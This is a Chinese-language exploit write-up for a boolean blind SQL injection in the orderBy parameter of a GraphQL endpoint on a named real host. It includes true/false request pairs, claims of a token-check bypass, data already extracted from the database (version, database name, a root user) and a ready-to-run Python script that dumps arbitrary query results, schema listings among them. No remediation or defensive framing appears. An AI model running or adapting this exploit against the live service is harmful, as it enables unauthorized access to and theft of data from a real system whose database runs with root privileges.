# DCD GraphQL contentList(orderBy) ORDER BY 布尔盲注

## 结论
`dcdgateway.keledge.com/transfer/dcd/php/graphql` 的 `contentList` 查询字段 `orderBy` 被直接拼接进：

```sql
ORDER BY {orderBy} DESC LIMIT {ps}
```

`orderBy` 支持反引号，`#` 可注释掉后续 `DESC LIMIT`。通过 `CASE WHEN <条件> THEN Id ELSE -Id END` 控制首行排序方向，`ps=1` 时真/假条件首行 `Id` 稳定差分，构成无回显布尔盲注。DB 连接账号为 root（最高权限），可带出任意库/表/列。

## 前置条件
- 无需任何账号 / 登录态 / 有效 token：token 传任意值（如 x）即通过签名校验，签名不校验。
- `Content-Type: application/x-www-form-urlencoded`。
- 每个请求换新 Nonce（复用旧 Nonce 返回 `Code 13` 防重放）。
- 公共参数建议带全：`BridgePlatformName=aqrcloud_web&appid=142&apiversion=1.0&platform=web&Nonce=<随机uuid>&timestamp=<unix秒>&token=x`

## 原始请求（真/假对照，ps=1）

条件真（首行 Id 升序 → 1108321331197251584）：

```
POST /transfer/dcd/php/graphql
Content-Type: application/x-www-form-urlencoded

operationName=&query=query{contentList(orderBy:"CASE WHEN (SELECT LENGTH(@@version))>0 THEN Id ELSE -Id END #`x",ps:1){ItemList{Id}}}&variables={}&appid=142&token=x
```

响应：

```json
{"Success":true,"Data":{"contentList":{"ItemList":[{"Id":"1108321331197251584"}]}}}
```

条件假（首行 -Id 升序 → 1145421289867968512）：

```
POST /transfer/dcd/php/graphql
Content-Type: application/x-www-form-urlencoded

query=query{contentList(orderBy:"CASE WHEN (SELECT LENGTH(@@version))>100 THEN Id ELSE -Id END #`x",ps:1){ItemList{Id}}}
```

响应：

```json
{"Success":true,"Data":{"contentList":{"ItemList":[{"Id":"1145421289867968512"}]}}}
```

## 判据
- `ps=1` 时读 `Data.contentList.ItemList[0].Id`：
  - `= 1108321331197251584` → 条件为真（Id 升序）
  - `= 1145421289867968512` → 条件为假（-Id 升序）

## 提取方法
逐位二分：`ASCII(REVERSE(LEFT((<子查询>), i)))`，每个字符约 8 次请求（log2 256）。

已实测带出：
- `@@version` = `5.7.32-0ubuntu0.18.04.1-log`
- `database()` = `aqr_server_v3`
- `user()` = `root@iZ8vb4cqpmmplb12gtav?`（28 字符，root 最高权限账号，Alibaba Cloud）

## 复用脚本（python-requests）

```python
#!/usr/bin/env python3
# DCD GraphQL contentList(orderBy) ORDER BY 布尔盲注提取器
# 用法：python3 dcd_contentlist_orderby_blind.py "SELECT @@version"
#       python3 dcd_contentlist_orderby_blind.py "SELECT user()"
#       python3 dcd_contentlist_orderby_blind.py "SELECT GROUP_CONCAT(schema_name) FROM information_schema.schemata"
import requests, uuid, time, sys

URL = "https://dcdgateway.keledge.com/transfer/dcd/php/graphql"
TRUE_ID  = "1108321331197251584"   # 条件真时首行 Id（Id 升序）
FALSE_ID = "1145421289867968512"   # 条件假时首行 Id（-Id 升序）

def nonce():
    return uuid.uuid4().hex

def run(condition):
    """condition 为 SQL 布尔表达式，返回 True/False"""
    orderby = f'CASE WHEN ({condition}) THEN Id ELSE -Id END #`x'
    data = {
        "operationName": "",
        "query": f'query{{contentList(orderBy:"{orderby}",ps:1){{ItemList{{Id}}}}}}',
        "variables": "{}",
        "BridgePlatformName": "aqrcloud_web",
        "appid": "142",
        "apiversion": "1.0",
        "platform": "web",
        "Nonce": nonce(),
        "timestamp": str(int(time.time())),
        "token": "x",
    }
    r = requests.post(URL, data=data, timeout=15, verify=False)
    j = r.json()
    ids = j.get("Data", {}).get("contentList", {}).get("ItemList", [])
    if not ids:
        return None  # 请求异常/被防重放，调用方应重试
    return ids[0]["Id"] == TRUE_ID

def extract(expr, maxlen=256):
    result = ""
    for i in range(1, maxlen + 1):
        lo, hi = 0, 255
        while lo < hi:
            mid = (lo + hi + 1) // 2
            cond = f"ASCII(REVERSE(LEFT(({expr}),{i})))>{mid-1}"
            r = run(cond)
            if r is None:
                time.sleep(0.2); r = run(cond)   # 防重放重试一次
            if r:
                lo = mid
            else:
                hi = mid - 1
        if lo == 0:
            break
        result += chr(lo)
        sys.stdout.write(chr(lo)); sys.stdout.flush()
    print()
    return result

if __name__ == "__main__":
    expr = sys.argv[1] if len(sys.argv) > 1 else "SELECT @@version"
    print("提取:", expr)
    print("结果:", extract(expr))
```

## 常见失败原因
1. 复用旧 Nonce → 返回 `Code 13` 防重放，换新 Nonce 重发。
2. 漏掉 orderBy 末尾 `#` 注释 → SQL 语法错误（`DESC LIMIT` 未闭合）。
3. orderBy 内反引号 ` 与引号未做 URL 编码 → 请求体解析错位。
4. `ps` 不是 1 → 首行差分不稳定，无法稳定判真/假。